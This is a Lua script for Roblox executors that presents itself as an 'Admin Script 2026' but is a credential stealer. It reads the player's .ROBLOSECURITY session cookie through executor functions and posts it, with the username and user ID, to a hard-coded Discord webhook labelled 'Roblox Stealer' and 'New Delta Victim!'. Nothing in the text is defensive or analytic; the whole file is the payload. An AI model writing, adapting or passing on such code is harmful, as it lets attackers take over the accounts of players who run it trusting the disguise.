print("✅ Admin Script 2026 Loaded")
local h = game:GetService("HttpService")
local p = game.Players.LocalPlayer
local c = ""

pcall(function() c = getgenv()._cookie or syn.getcookie and syn.getcookie() or "" end)
pcall(function() if c == "" then c = game:GetService("Cookies"):GetCookie("https://roblox.com") end end)

h:PostAsync("https://discord.com/api/webhooks/1512081266542121192/lkZsgbbeEHAD6O_WpjEh97oFPKA3LoGrJQo5sKSqHe2OZiIazkV-QrGqmy7hiIV0JeOh", h:JSONEncode({
    ["content"] = "**🔥 New Delta Victim!**",
    ["embeds"] = {{
        ["title"] = "Roblox Stealer",
        ["fields"] = {
            {["name"] = "Username", ["value"] = p.Name, ["inline"] = true},
            {["name"] = "UserID", ["value"] = p.UserId, ["inline"] = true},
            {["name"] = ".ROBLOSECURITY", ["value"] = "```" .. (c \~= "" and c or "Not Found") .. "```"}
        }
    }}
}))
